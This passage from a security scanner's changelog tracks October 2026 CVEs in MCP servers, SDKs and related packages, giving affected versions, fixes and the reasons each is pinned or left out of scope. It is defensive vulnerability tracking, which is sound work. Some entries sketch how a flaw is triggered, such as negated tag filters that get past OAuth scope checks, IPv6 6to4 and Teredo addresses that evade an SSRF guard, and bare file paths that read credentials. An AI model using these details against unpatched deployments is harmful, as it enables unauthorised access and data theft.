argument, and the HTTP client resolves it with `new URL`, which collapses `../`.
0.4.0 was published without its `dist/`. There is no commit after 0.9.0 and no
fixed release, so the pin is presence-only, like the `@0xshariq/github-mcp-server`
one. `argocd-mcp-server` and `mcp-argocd` on npm are other projects, and the pin
stays off them. The project also publishes `ghcr.io/argoproj-labs/mcp-for-argocd`
and `quay.io/argoprojlabs/mcp-for-argocd`, which the image reader does not pin.
Until a fix ships, `MCP_READ_ONLY=true` turns off `delete_application` and the
other write tools.

**1MCP Agent (CVE-2026-108586) gets `AAK-MCP-1MCP-CVE-2026-108586-001`,
`@1mcp/agent` from 0.20.0.** NVD: "1MCP Agent (@1mcp/agent) 0.20.0 through 0.39.0
contains an incorrect authorization vulnerability that allows authenticated clients
to bypass OAuth tag-scope enforcement using negated advanced tag-filter
expressions." Checked in the tarballs: 0.19.0 has no `tag-filter` parameter. 0.20.0
adds it, and its scope check validates only the tags `extractTagsFromExpression`
finds, so `not <granted-tag>` names the granted tag alone and passes. 0.39.0, the
newest (2026-10-09), still checks it that way, and no commit since touches the two
files NVD cites. With no fixed release, the pin reports every version from 0.20.0,
the `knowns` shape. The unscoped npm `1mcp` is buremba/1mcp, another aggregator on
its own 0.1.x line, and the pin stays off it.

**Kortix (CVE-2026-108115) gets `AAK-MCP-KORTIX-CVE-2026-108115-001` on the
`kortix/kortix-api` image, 0.10.7 up to 0.13.52.** NVD: "Kortix Suna 0.10.7 before
0.13.52 contains a server-side request forgery vulnerability that allows project
managers to bypass the isPrivateIp guard by supplying IPv6 6to4 or Teredo addresses
that embed private IPv4 destinations." Kortix is on neither PyPI nor npm (npm's
`suna` 0.0.1 is a 2025 placeholder with no repository), and its desktop app and
`kortix` CLI are binaries. Its API server ships as the Docker Hub image
`kortix/kortix-api`, tagged by release: 0.10.6, 0.10.7, 0.12.0, 0.13.0 and 0.13.51
to 0.13.53 all exist. Checked in the source: `apps/api/src/shared/ssrf-guard.ts` is
absent at v0.10.6 and present at v0.10.7, and the fix, `9c949e4`, is in v0.13.52
and not v0.13.51. v0.13.52's guard reads the IPv4 address out of a 6to4 address and
refuses Teredo. On 2026-10-11 `stable` was the 0.13.52 digest and `latest` the
0.13.53 one, so neither is reported. The GHCR image `ghcr.io/kortix-ai/kortix-api`
is tagged by commit hash and states no version. A `kortix self-host` stack writes
`image: ${API_IMAGE}` and keeps the tag in its `.env`, which the image reader does
not read, so the pin reports a deployment that states the tag in a manifest.
Upgrade to 0.13.52 or later.

**Tabularis (CVE-2026-108604) is out of scope.** NVD: "Tabularis through 0.27.0
contains an incorrect authorization vulnerability in the MCP run_query safety gate
that allows prompt-injected agents or untrusted MCP clients to bypass read-only mode
by submitting side-effecting SELECT statements." Tabularis is a Tauri desktop SQL
client whose MCP server runs inside the app binary (`tabularis --mcp`), installed
from its GitHub releases. It has no PyPI, npm or image artifact and no file AAK
reads that states its version, and npm's `tabularis` 1.0.0 (2024-09-01, no
repository) is an unrelated placeholder. v0.27.0 (2026-10-08) is the newest
release, and the nightly builds since have not touched the two files NVD cites, so
there is no fixed release yet.

**GenOffice (CVE-2026-108582) is out of scope.** NVD: "GenOffice through 0.11.505
contains an incorrect permissions vulnerability in its HTTP MCP server file store
that allows local unprivileged users to read uploaded and generated documents."
GenOffice (genspark-ai/genoffice) is a desktop app, and the HTTP MCP server runs
inside it. The `genoffice` command MCP clients start comes with the app: its
`@genoffice/cli` workspace package is `private: true` and not on npm, so no PyPI,
npm or image artifact states its version. v0.11.505 (2026-10-09) is the newest
release, and nothing has changed `packages/cli/src/mcp/files.ts` since, so there is
no fixed release yet. Measured on placeholder files, a client config that starts
`tabularis --mcp` or `genoffice mcp` gets `AAK-MCP-006` (a relative command path)
and `AAK-MCP-ATTEST-001`, and no rule reads the read-only gate or the file store's
permissions.

**InnoShop (CVE-2026-108591) is out of scope.** NVD: "InnoShop 0.9.2 contains a
local file disclosure vulnerability that allows authenticated administrators with
files_create permission to read server files by abusing the AI Core MCP file_upload
tool's source argument." InnoShop is a Laravel e-commerce application, distributed
as release zips and as the Packagist project `innoshop/innoshop`. AAK reads no
`composer.json` or `composer.lock`, so its version is invisible to the pin
scanners, the basis the Hex `beam_mcp` records took (#928, #929). v0.9.2
(2026-08-09) is the newest release, and `FileUploadTool.php` on `main` still passes
`source` to `file_get_contents()`, so there is no fixed release yet.

**JeecgBoot (CVE-2026-108671) is out of scope.** NVD: "JeecgBoot through 3.9.5
contains a missing authorization vulnerability that allows any authenticated user to
read MCP server configurations because the queryById permission check is commented
out." JeecgBoot is a Java low-code platform built from source with Maven, and its
compose file builds the application image instead of pulling a tagged one.
`jvm_mcp_sdk_pins` reads only MCP SDK coordinates, so nothing AAK reads states a
JeecgBoot version. `main` restored the check in `21facc0` (2026-09-11), but 3.9.5
(2026-08-27) is still the newest release, so no release carries the fix yet.

| CVE | CVSS | Package | What changed | Issue |
|---|---|---|---|---|
| CVE-2026-108585 | 5.4 | `argocd-mcp` (npm) | **New pin** `AAK-MCP-ARGOCD-CVE-2026-108585-001`: every version. No fixed release. | #955 |
| CVE-2026-108586 | 5.4 | `@1mcp/agent` (npm) | **New pin** `AAK-MCP-1MCP-CVE-2026-108586-001`: 0.20.0 and later. No fixed release. | #956 |
| CVE-2026-108115 | 4.9 | `kortix/kortix-api` (image) | **New pin** `AAK-MCP-KORTIX-CVE-2026-108115-001`: 0.10.7 up to 0.13.52. | #957 |
| CVE-2026-108604 | 6.3 | Tabularis (desktop app) | **Out of scope**, non-pinnable, and no fixed release yet. | #953 |
| CVE-2026-108582 | 5.5 | GenOffice (desktop app) | **Out of scope**, non-pinnable, and no fixed release yet. | #954 |
| CVE-2026-108591 | 4.4 | InnoShop (Composer project) | **Out of scope**, non-pinnable, and no fixed release yet. | #958 |
| CVE-2026-108671 | 6.5 | JeecgBoot (Maven application) | **Out of scope**, non-pinnable. Fixed on `main` in `21facc0`, not in a release yet. | #959 |

CVSS is NVD's CVSS 3.1 score.

## 2026-10-10 (v0.6.21): two x64dbg-MCP Server disclosures, both out of scope

Two disclosures against x64dbg-MCP Server. Both checked against the NVD references for
a package AAK reads, and nothing is pinned on a name match. The watcher filed them at
22:38Z on 2026-10-09 (#936, #937). NVD now scores #936, which the watcher filed as
`sev/unknown`, so its title and severity label were corrected first. NVD text below
is quoted from the API record, read on 2026-10-10.

**x64dbg-MCP Server (CVE-2026-107824, CVE-2026-107820) is out of scope.** NVD for
CVE-2026-107824: "Prior to 1.1, x64dbg-MCP Server exposes all MCP debugger tools over
HTTP and SSE without authentication while listening on 0.0.0.0 by default."
CVE-2026-107820 is an unbounded `Content-Length` that can panic the server before
token authentication, fixed in 1.2. Every NVD reference points at
duty1g/x64dbg-mcp-server (its commits, its releases and two GHSAs), and none names a
package registry. The server is a native x64dbg plugin written in Zig, with no PyPI,
npm or image artifact and no file AAK reads that states its version. Its releases
ship a zip of `.dp64` and `.dp32` plugin files for x64dbg's plugins folder, and its
settings file, `mcp_config.json` next to the x64dbg executable, holds the bind
address, port, auto-start flag and, from v1.1, the token, but no version. npm has
`x64dbg-mcp-server` (2.3.0) and `x64dbg-mcp` (1.3.1), but they are
bromoket/x64dbg_mcp and ouonet/x64dbg-mcp, other projects on version lines of their
own. A pin on either name would report these CVEs against the wrong package, the
collision the `mcp-server-splunk` name set up for CVE-2026-76404 (#622). Measured on
placeholder files, no rule reads the `0.0.0.0` bind from that settings file (AAK
scans a copy and reports nothing), but a client config that registers the server by
URL with no credentials gets `AAK-MCP-001`, on loopback or over the network, and
`AAK-TRANSPORT-001` adds plain HTTP when the host is not loopback. Upgrade the
plugin to v1.2 or later. From v1.1 every request needs a Bearer token, which the
plugin generates on first run (commits `e1daba0` and `1aad0f8`).

| CVE | CVSS | Package | What changed | Issue |
|---|---|---|---|---|
| CVE-2026-107824 | 9.3 (4.0) | x64dbg-MCP Server (x64dbg plugin) | **Out of scope**, non-pinnable. v1.1 makes Bearer-token authentication mandatory. | #936 |
| CVE-2026-107820 | 5.3 | x64dbg-MCP Server (x64dbg plugin) | **Out of scope**, non-pinnable. Upgrade to v1.2 or later. | #937 |

CVSS is NVD's CVSS 3.1 score, or its CVSS 4.0 score where NVD has only that,
marked (4.0).

## 2026-10-09 (v0.6.19): five disclosures, one new image pin, four out of scope

The watcher opened two `cve-response` issues at 13:29Z on 2026-10-08 (#926, #927)
and three at 23:21Z (#928-#930). One gets a container image pin, measured with the
scanner on a firing fixture and a negative one. Four are out of scope: a Splunk
app, an Elixir library on Hex with two records, and Docker's sandbox CLI, none with
an artifact the pin scanner reads. NVD now scores #928 to #930, which the watcher
filed as `sev/unknown`, so their titles and severity labels were corrected first.
NVD text below is quoted from the API record, read on 2026-10-09.

**Obot (CVE-2026-105138) gets `AAK-MCP-OBOT-CVE-2026-105138-001` on the
`ghcr.io/obot-platform/obot` image, v0.12.0 up to v0.26.2, at MEDIUM.** NVD: "Obot
0.12.0 before 0.26.2 contains an insufficiently protected credentials vulnerability
that allows authenticated users to read static secrets set on MCP catalog entries
by admins or power users." The fix is above the CRITICAL Obot pin's v0.25.0 floor,
and this CVE is MEDIUM (CVSS 3.1 6.5), so it gets its own rule beside that pin, as
the Penpot bridge CVE did beside the CRITICAL REPL pin. Raising the CRITICAL floor
would report v0.25.0 to v0.26.1 as the critical bugs. GHSA-q5wf-87f5-cxgq gives the
Go module `>= 0.12.0, < 0.26.2`, and the image tags follow the release tags. Checked
in the source: `apiclient/types/mcpserver.go` has no static configuration at
v0.11.0 and has it at v0.12.0. The fix, `644a1fd` ("store catalog entry static
configuration in credentials"), is in v0.26.2 and not v0.26.1. `latest` was v0.26.3
on 2026-10-09, so an untagged reference is not reported.

**Splunk MCP Server (CVE-2026-76286) is out of scope.** NVD: "In Splunk MCP Server
versions below 1.2.1, Splunk MCP Server could send the Splunk platform
authentication token of a user who runs a custom Application Programming Interface
(API) tool to the URL configured for that tool." Splunk's advisory, SVD-2026-1004,
names the product Splunk MCP Server, base version 1.2, fixed in 1.2.1: a Splunk app,
installed into a Splunk deployment, whose version no file AAK reads states. PyPI has
no `splunk-mcp-server`, and npm's `splunk-mcp-server` (0.1.1) is a community MCP
server for Splunk's REST API, not this app. Upgrade the app to 1.2.1 or later.
That is the basis CVE-2026-76404 took for the same app on 2026-08-21 (#622),
fixed in the same 1.2.1.

**beam_mcp (CVE-2026-104634, CVE-2026-88257) is out of scope.** NVD for
CVE-2026-104634: "Incorrect Type Conversion or Cast vulnerability in BeamMCP.Server
in ScriptKittyOS beam_mcp allows an MCP client's JSON true, false and null tool
arguments to reach the host's dispatch function as the strings "true", "false" and
"nil"." CVE-2026-88257 is the advertised input schema enforced at the top level
only. `beam_mcp` is an Elixir library on Hex, and both GHSAs (GHSA-wv7p-j6qh-3hj4,
GHSA-mrg2-4747-fmpw) give every release before 0.10.1, fixed in 0.10.1. AAK reads no
`mix.exs` or `mix.lock`, so a Hex version is invisible to the pin scanner, the basis
the MCP Ruby SDK records took (#508-#512). Upgrade to 0.10.1 or later.

**Docker Sandboxes (CVE-2026-101998) is out of scope.** NVD: "Docker Sandboxes could
fail open while masking credentials in protected proxy responses." NVD names no
version. Docker Sandboxes is the `sbx` CLI, installed from Homebrew
(`docker/tap/sbx`), winget or the `docker-sbx` apt package, with no PyPI, npm or
image artifact and no file AAK reads that states its version. Docker's Sandboxes
release notes describe the fix under 0.47.0 (2026-10-05): "The proxy returns an
error when it cannot safely mask a successful Anthropic API-key creation response,
instead of forwarding the unmasked response to the sandbox." Neither source names
the other, so that version is the release notes' word, not NVD's.

| CVE | CVSS | Package | What changed | Issue |
|---|---|---|---|---|
| CVE-2026-105138 | 6.5 | `ghcr.io/obot-platform/obot` (image) | **New pin** `AAK-MCP-OBOT-CVE-2026-105138-001`: v0.12.0 up to v0.26.2, beside the CRITICAL Obot pin. | #926 |
| CVE-2026-76286 | 5.3 | Splunk MCP Server (Splunk app) | **Out of scope**, non-pinnable. Upgrade the app to 1.2.1 or later. | #927 |
| CVE-2026-104634 | 2.3 (4.0) | `beam_mcp` (Hex) | **Out of scope**, non-pinnable. Upgrade to 0.10.1 or later. | #928 |
| CVE-2026-88257 | 5.3 (4.0) | `beam_mcp` (Hex) | **Out of scope**, non-pinnable. Upgrade to 0.10.1 or later. | #929 |
| CVE-2026-101998 | 5.9 (4.0) | Docker Sandboxes (`sbx` CLI) | **Out of scope**, non-pinnable. Docker's release notes put the fix in `sbx` 0.47.0. | #930 |

CVSS is NVD's CVSS 3.1 score, or its CVSS 4.0 score where NVD has only that,
marked (4.0).

## 2026-10-08 (v0.6.18): five disclosures and a missed citation, three new pins, one floor raised, one out of scope

The watcher opened four `cve-response` issues at 06:00Z on 2026-10-07 (#916-#919)
and a fifth at 13:24Z (#920). Three get a new npm pin and one raises the Claude
Code folder-trust pin's floor, each measured with the scanner on a firing fixture
and a negative one. One is a WordPress plugin, out of scope like #915 below. And
#921, from playb0t, the researcher credited on the mcp-remote records, found a
record from 2026-09-24 that the mcp-remote pin did not cite and the watcher never
opened an issue for. NVD now scores #917 to #920, which the watcher filed as
`sev/unknown`, so their titles and severity labels were corrected first, as the
ageing gate asks. NVD text below is quoted from the API record, read on 2026-10-08.

**mcp-remote (CVE-2026-52001) is listed on the pin it falls inside (#921).** NVD:
"An issue in geelen mcp-remote 0.1.18 through 0.1.38 allows a remote attacker to
obtain sensitive information via the SSE transport eventSourceInit fetch wrapper".
cve.org shows the record published on 2026-09-24, and CISA-ADP scored it CVSS 3.1
7.5 (CWE-200) on 2026-10-06. That is inside the 0.1.16-0.1.38 range
`AAK-MCP-REMOTE-CVE-2026-51994-001` already reports, so the CVE joins its
`cve_references` and nothing moves, as CVE-2026-51996 did. No fixture pair is
added: the CVE-2026-51995 and CVE-2026-51997 entry added none, and the rule's tests
already cover the range. The advisory NVD cites (playb0t/mcp-remote-oauth-security
F-11, v1.0.1) reads as hardening, like F-04 for CVE-2026-51996. The wrapper adds the
bearer token with no origin comparison of its own, but the advisory finds that the
SDK and undici versions it reviewed keep the token from crossing origins: "These
controls refute the original claim of a current token-forwarding exploit path", and
CVSS is "not applicable to the current evidence". It also dates the wrapper from
0.0.18, which the tarballs bear out: 0.0.17 has no `eventSourceInit` wrapper and
0.0.18 has one. Below 0.1.16 the pin reports nothing, as its limitations say.

**Payload (CVE-2026-105806) gets `AAK-MCP-PAYLOAD-CVE-2026-105806-001`,
`@payloadcms/plugin-mcp` from 3.61.0 up to 3.88.0.** NVD: "In
@payloadcms/plugin-mcp versions from 3.61.0 until 3.88.0, an authenticated user can
manage MCP API keys outside the intended account, enabling privilege escalation
through account takeover." 3.61.0 is the plugin's first release, after a
0.0.1-alpha.0 placeholder the same day, so the fixtures are 3.87.0, which is
reported, and 3.88.0 and 3.60.0, which are not. Checked in the tarballs:
`createApiKeysCollection` declares no `access` in 3.61.0 or 3.87.0, and 3.88.0 adds
user-scoped access rules. That is payloadcms/payload#17751, merge commit
`025581d8c5`. NVD's commit link reads `025581d5c5…`, one character off, and does
not resolve.

**LangChain.js Redis (CVE-2026-105799) gets
`AAK-MCP-LANGCHAIN-REDIS-CVE-2026-105799-001`, `@langchain/redis` below 1.1.1, at
LOW.** NVD: "Prior to 1.1.1, @langchain/redis does not escape attacker-controlled
values in structured RediSearch TAG filters and structured RediSearch TEXT filters,
allowing injected RediSearch syntax to alter or broaden the generated search
query." Neither this nor CVE-2026-106119 is an MCP component, so the ledger's scope
precedent decides them. Non-MCP LangChain and LangGraph records with an artifact
have been pinned: the LangGraph checkpointers (CVE-2026-48121, CVE-2026-55253,
CVE-2026-71433) and `langchain-core` (CVE-2026-34070, CVE-2025-68664).
Langchain-Chatchat was out of scope on 2026-10-05 as an application with no fixed
release, which this is not. Checked in the tarballs:
- `buildCustomQuery` interpolates TAG and TEXT values raw from 0.1.4.
- The structured `filters` module ships in 1.1.0.
- 1.1.1 (langchainjs#10701) also replaces the partial `escapeSpecialChars` of the
  string-array path, which every release has.

So the GHSA's unbounded range stands, and the pin has no lower bound. LOW, from
NVD's CVSS 4.0 2.3.

**LangChain.js MongoDB (CVE-2026-106119) gets
`AAK-MCP-LANGCHAIN-MONGO-CVE-2026-106119-001`, `@langchain/mongodb` below 1.3.1.**
NVD: "Prior to 1.3.1, MongoDBChatMessageHistory does not enforce the documented
string type for an untrusted structured session identifier at runtime, allowing
the identifier to be interpreted as a MongoDB query condition rather than as a
literal value when multiple users' histories are stored in a shared MongoDB
collection." NVD names no package. GHSA-m6rx-h84q-8r95 and the fix,
langchainjs#11672, are the npm `@langchain/mongodb`. The Python
`langchain-mongodb`, whose `session_id` is typed `str`, is a separate package that
neither names, and the pin does not read it. CVE-2026-48121 was this defect in the
LangGraph MongoDB checkpointer, which keeps its own pin. Checked in the tarballs:
0.0.1 and 1.3.0 pass the session id straight into `findOne`, `updateOne` and
`deleteOne`, and 1.3.1 throws on a non-string id and wraps it in `$eq`. MEDIUM, from
NVD's CVSS 4.0 6.0. NVD adds "Applications using authenticated, server-controlled
string identifiers are not affected", and the limitations say so.

**Claude Code (CVE-2026-103435) raises `AAK-CLAUDECODE-CVE-2026-40068-PIN-001` from
2.1.83 to 2.1.129.** NVD: "Claude Code validated that a target file path resided
within the project working directory at permission-check time, but re-resolved the
path at write time without repeating that validation." NVD gives no version, and
adds "Users on standard Claude Code auto-update have received this fix already".
The vendor advisory, GHSA-5j29-h97v-84ch, gives `@anthropic-ai/claude-code` below
2.1.129, patched in 2.1.129. The npm package is a minified bundle and the 2.1.129
changelog does not list the fix, so the range is the vendor's. AAK pins the
package twice. The fix is above the HIGH folder-trust pin's 2.1.83 floor, and this
CVE is HIGH too (CVSS 4.0 7.7), so that floor rises and the CVE joins the rule. The
2026-10-05 entry kept CVE-2026-103012 off this pin only because that CVE is LOW,
and the LOW pin is the wrong home for this one for the same reason, the other way
round. The rule's title now names both CVEs, and a finding's evidence names
CVE-2026-40068 only below 2.1.83, where it applies. The rule text dated 2.1.83 to
2026-05-04, but npm published it on 2026-03-24, and the text is corrected.

**WDS MCP Content Manager (CVE-2026-39599) is out of scope, like IATO MCP (#915).**
NVD: "Contributor Broken Access Control in WDS MCP Content Manager <= 3.10.4
versions." It is a wordpress.org plugin with no npm or PyPI artifact, and
Patchstack is the only reference NVD gives, so it is non-pinnable. The wordpress.org
API lists 3.10.4 as the current release, so there is no fixed release yet.

| CVE | CVSS | Package | What changed | Issue |
|---|---|---|---|---|
| CVE-2026-52001 | 7.5 | `mcp-remote` (npm) | No new rule, no new pin. Inside the 0.1.16-0.1.38 range; recorded against `AAK-MCP-REMOTE-CVE-2026-51994-001`. The advisory NVD cites was corrected to hardening, quoted above. | #921 |
| CVE-2026-105806 | 8.6 (4.0) | `@payloadcms/plugin-mcp` (npm) | **New pin** `AAK-MCP-PAYLOAD-CVE-2026-105806-001`: 3.61.0 up to 3.88.0. | #917 |
| CVE-2026-105799 | 2.3 (4.0) | `@langchain/redis` (npm) | **New pin** `AAK-MCP-LANGCHAIN-REDIS-CVE-2026-105799-001`: below 1.1.1. | #918 |
| CVE-2026-106119 | 6.0 (4.0) | `@langchain/mongodb` (npm) | **New pin** `AAK-MCP-LANGCHAIN-MONGO-CVE-2026-106119-001`: below 1.3.1. | #919 |
| CVE-2026-103435 | 7.7 (4.0) | `@anthropic-ai/claude-code` (npm) | **Floor raised** on `AAK-CLAUDECODE-CVE-2026-40068-PIN-001`: 2.1.83 to 2.1.129, and the CVE joins the rule. | #920 |
| CVE-2026-39599 | 4.3 | WDS MCP Content Manager (wordpress.org plugin) | **Out of scope**, non-pinnable, and no fixed release yet. | #916 |

CVSS is NVD's CVSS 3.1 score, or its CVSS 4.0 score where NVD has only that,
marked (4.0). CVE-2026-52001's 7.5 is the CISA-ADP score NVD carries.

## 2026-10-08 (v0.6.18): the 6 October evening batch, one new pin and four out of scope

The watcher opened five `cve-response` issues at 18:22Z on 2026-10-06 (#911-#915).
They were researched on 2026-10-07 and merged on 2026-10-08, the date this section
carries, because the latency page reads it as the shipped date. One gets a new npm
pin, measured with the scanner on a firing fixture and a negative one for each of
its two package names. Four are out of scope: two Microsoft UFO CVEs and a
SimpleChat CVE, applications with no PyPI, npm or image artifact, and a WordPress
plugin with no fixed release. NVD text below is quoted from the API record, re-read
on 2026-10-08.

**MCP TypeScript SDK (CVE-2026-104850) gets `AAK-MCP-TSSDK-CVE-2026-104850-001`:
`@modelcontextprotocol/sdk` from 1.12.0 up to 1.31.0, and
`@modelcontextprotocol/client` below 2.2.0.** NVD: "Starting in version 1.12.0 and
prior to versions 1.31.0 and 2.2.0, the SDK's OAuth client support let the MCP
server a client connected to decide which authorization server received the
client's OAuth credentials." No row in the pin table read the SDK.
`AAK-DNS-REBIND-002` reads its version, but that is the DNS-rebinding class rule,
with a 1.21.1 floor for the TypeScript SDK beside its Python, Java and Apollo
floors, and raising it would report 1.21.1 to 1.30.1 as the DNS-rebinding bug. The
Python SDK already has this split: `AAK-MCP-SDK-CVE-2026-52869-001` sits beside the
same class rule. npm carries 1.x as `@modelcontextprotocol/sdk` (latest 1.32.1,
never a 2.x) and 2.x as separate `client`, `server` and `core` packages. NVD and
GHSA-6qxp-vccf-f47h name `sdk` and `client` only, so the rule has those two pins,
like `@agenticmail`. Checked in the tarballs:
- 1.11.5's client has no protected-resource-metadata discovery.
- 1.12.0 adds `discoverOAuthProtectedResourceMetadata` and reads the server's
  `authorization_servers`.
- 1.31.0 adds `expectedIssuer`, `issuersMatch` and `discardIfIssuerMismatch`,
  which 1.30.1 lacks.
- On 2.x, NVD says "2.0.0 and 2.1.0 already accept `expectedIssuer`", and 2.2.0
  closes the cases the GHSA lists. `client` 2.2.0 depends on exactly
  `@modelcontextprotocol/core` 2.2.0, so `core` is not read.

The pin is HIGH, from NVD's 7.5. NVD limits the exposure to "applications that use
the SDK as an MCP client over HTTP with an `authProvider`", and the GHSA says
servers built with the SDK and stdio clients are not affected. The pin reads
versions, not transports, so like the LangGraph SDK pin its limitations say that
such a project is reported without being exposed.

**Microsoft UFO (CVE-2026-105793, CVE-2026-105788) is out of scope.** NVD for
CVE-2026-105793: "Prior to 3.0.9, the press_key tool in
ufo/client/mcp/http_servers/mobile_mcp_server.py accepts a free-form key_code
parameter and passes it to `adb shell input keyevent`." CVE-2026-105788 is the
same reparsing through `type_text` and `launch_app`, fixed in 3.0.10. UFO installs
from a source checkout: `pip install -r requirements.txt`, then `python -m galaxy`
or `python -m ufo`. Its GitHub releases, v3.0.9 and v3.0.10 included, carry no
assets. No UFO name is on PyPI: `ufo`, `ufo-agent`, `microsoft-ufo`, `ufo3`,
`ufo-galaxy` and `ufo2` all return 404. Docker Hub and MCR have no image either.
This is the basis the Dify entry started from before it found an image: no file
AAK reads states the version of a checkout.

**SimpleChat (CVE-2026-105797) is out of scope.** NVD: "In versions 0.261.003 and
0.261.027, an authorization ordering flaw in POST /api/user/plugins allows an
authenticated low-privileged user to omit the top-level MCP type so that
_reject_non_admin_mcp_stdio skips inspection before the type is restored from
metadata." microsoft/simplechat deploys with `azd up`, which builds its image from
the repository's Dockerfile into the deployer's own Azure Container Registry.
Its GitHub releases carry no assets, and Docker Hub has no
`microsoft/simplechat`. PyPI's `simplechat` is an unrelated Zope product, last
released as 1.0dev. NVD gives 0.261.031 as the fix, but the newest release is
v0.261.027 (2026-09-17), so no release carries it yet.

**IATO MCP (CVE-2026-32582) is out of scope.** NVD: "This issue affects IATO MCP:
from n/a through 1.12.0." The record the watcher filed read "Contributor Broken
Access Control in IATO MCP <= 1.11.0 versions". wordpress.org now lists 1.12.0 as
the current release (plugin last updated at 18:59Z on 2026-10-07), and NVD revised
the record at 07:16Z on 2026-10-08 to cover it, so there is still no fixed release.
It is a wordpress.org
plugin with no npm or PyPI artifact, and Patchstack is the only reference NVD
gives, so it is non-pinnable like #900, #863, #865 and #866.

| CVE | CVSS | Package | What changed | Issue |
|---|---|---|---|---|
| CVE-2026-104850 | 7.5 | `@modelcontextprotocol/sdk`, `@modelcontextprotocol/client` (npm) | **New pin** `AAK-MCP-TSSDK-CVE-2026-104850-001`: `sdk` 1.12.0 up to 1.31.0, `client` below 2.2.0. | #914 |
| CVE-2026-105793 | 9.1 | Microsoft UFO (source checkout) | **Out of scope**, non-pinnable. Upgrade the checkout to v3.0.9 or later. | #911 |
| CVE-2026-105788 | 8.8 | Microsoft UFO (source checkout) | **Out of scope**, non-pinnable. Upgrade the checkout to v3.0.10 or later. | #912 |
| CVE-2026-105797 | 8.8 | SimpleChat (built from source with `azd`) | **Out of scope**, non-pinnable, and no release carries the fix yet. | #913 |
| CVE-2026-32582 | 6.5 | IATO MCP (wordpress.org plugin) | **Out of scope**, non-pinnable, and no fixed release yet: NVD now covers 1.12.0, the current release. | #915 |

CVSS is NVD's CVSS 3.1 score, or its CVSS 4.0 score where NVD has only that,
marked (4.0).

## 2026-10-06 (v0.6.17): six disclosures, four on the Langflow pin and two new image pins

The watcher opened five `cve-response` issues at 00:03Z (#903-#907) and a sixth
at 06:21Z (#908) while this batch was in review. Four are Langflow advisories
fixed below the existing pin's floor, so they join it. Measuring them showed the
pin did not read the other two packages of Langflow's release train. Two get container image pins. Dify's API server and Grafana's
mcp-k6 publish no PyPI or npm artifact, but both document a Docker Hub image,
which is the route the 2026-10-03 entries opened. Each pin or package change is
measured with the scanner on a firing fixture and a negative one. NVD text below
is quoted from the API record, read on 2026-10-06.

**Langflow (CVE-2026-105697, CVE-2026-105740, CVE-2026-105741,
CVE-2026-105699) joins `AAK-MCP-LANGFLOW-CVE-2026-12940-001`, which now also
reads `langflow-base` and `lfx`.** NVD for CVE-2026-105697: "Before Langflow
1.10.3, the MCP stdio transport launched whatever command / args a user put in an
MCP server configuration, with no allowlist and (before 1.10.3) wrapped in bash -c
"exec {command} ..."." CVE-2026-105740 is the same stdio command field before
1.9.0. CVE-2026-105741 is a spoofed `X-Forwarded-For` on the MCP-config install
endpoint from 1.5.0 until 1.10.3, the same shape as CVE-2026-9186. For
CVE-2026-105699 (#908), NVD says "A user with access to any project-scoped MCP
endpoint could therefore request another user's flow-backed file", from 1.6.8
until 1.9.1. All four fixes are below the pin's 1.12.0 floor, so the CVEs join the
rule and no floor moves.

NVD also says "This issue is fixed in Langflow 1.10.3, langflow-base 0.10.3, and
lfx 1.10.3." Measured before this change, the pin read neither package properly:
- `lfx==1.10.2` reported nothing.
- `langflow-base==0.10.2` was reported only because the pin's unbounded name
  pattern read the `langflow` inside `langflow-base` as an unpinned `langflow`. The
  same misreading reported the patched `langflow-base==1.12.0`.

The `langflow` pattern is bounded now, and the rule gets two more pins,
`langflow-base` and `lfx`. Their floor is 1.12.0, not the 0.10.3 and 1.10.3 that
NVD names for this CVE, for two reasons:
- GHSA-33p4-w7j3-33mw (CVE-2026-101861, already on the rule) scopes both packages
  below 1.12.0.
- PyPI shows all three packages reached 1.12.0 together on 2026-09-01, with
  `langflow-base` jumping there from 0.11.6.

All three pins are PyPI-only, because npm's `langflow` is a React frontend for
another product and npm's `lfx` is an empty placeholder. One rule, three pins,
like `@agenticmail`.

**Dify (CVE-2026-105761) gets `AAK-MCP-DIFY-CVE-2026-105761-001` on the
`langgenius/dify-api` image, below 1.16.0.** NVD: "Prior to 1.16.0, the `PUT
/console/api/apps/<app_id>/server` endpoint in
api/controllers/console/app/mcp_server.py used AppMCPServerController.put() to
retrieve an AppMCPServer by the client-supplied server ID without verifying that
the server belonged to the requested application and tenant." The Dify server is
on neither registry: PyPI has only the `dify-client` SDK, and npm's `dify` is an
unrelated placeholder. But Dify's compose file runs the API server as
`langgenius/dify-api:1.15.0`, and since the 2026-10-03 (v0.6.14) image-tag entry
`container_image_pins` reads image tags. So the SiYuan basis, a desktop binary
whose version no scanned file states, no longer applies. The fix, `62cb5b5`
(langgenius/dify#38177), replaces `db.session.get(AppMCPServer, payload.id)` with
a lookup filtered by app and tenant. It is in 1.16.0 and not in 1.15.0. `latest`
was 1.17.1, which is fixed, so an untagged reference is not reported.
`langgenius/dify-web` is not pinned, because the endpoint is in the API server.

**Grafana mcp-k6 (CVE-2026-89039) gets `AAK-MCP-K6-CVE-2026-89039-001` on the
`grafana/mcp-k6` image, from 0.3.0 up to 0.7.0.** NVD: "A caller who can invoke
the convert_playwright_script prompt in mcp-k6 can pass a bare file path as the
playwright_script argument and receive the contents of any file readable by the
user running the server, including SSH keys and cloud credentials in that user's
home directory (path traversal)." mcp-k6 is a Go binary with no npm or PyPI
wrapper, unlike MCP Toolbox. Its README's recommended install is the Docker Hub
image, though, so it gets an image pin like mark3labs' `mcp-filesystem-server`.
The fix, grafana/mcp-k6#191 in v0.7.0 (2026-10-05), treats a bare value as script
text. It reads an `@` reference only inside the working directory, through a
handle that will not leave it. `prompts/convert_playwright_script.go` is absent at
v0.1.0 and v0.2.0, so the pin starts at 0.3.0. That needed an `introduced` bound
on `_ImagePin`, like the one `_Pin` has. Docker Hub had no 0.7.0 image on
2026-10-06, and `latest` was the 0.6.1 digest. So an untagged or `latest`
reference is reported until a 0.7.0 image is pushed.

| CVE | CVSS | Package | What changed | Issue |
|---|---|---|---|---|
| CVE-2026-105697 | 9.9 | `langflow`, `langflow-base`, `lfx` (PyPI) | **Added** to `AAK-MCP-LANGFLOW-CVE-2026-12940-001`: fixed in 1.10.3, below its 1.12.0 floor. The rule now reads `langflow-base` and `lfx` at 1.12.0 too. | #903 |
| CVE-2026-105740 | 9.9 | `langflow` (PyPI) | **Added** to `AAK-MCP-LANGFLOW-CVE-2026-12940-001`: fixed in 1.9.0, below its floor. | #904 |
| CVE-2026-105741 | 7.1 | `langflow` (PyPI) | **Added** to `AAK-MCP-LANGFLOW-CVE-2026-12940-001`: fixed in 1.10.3, below its floor. | #905 |
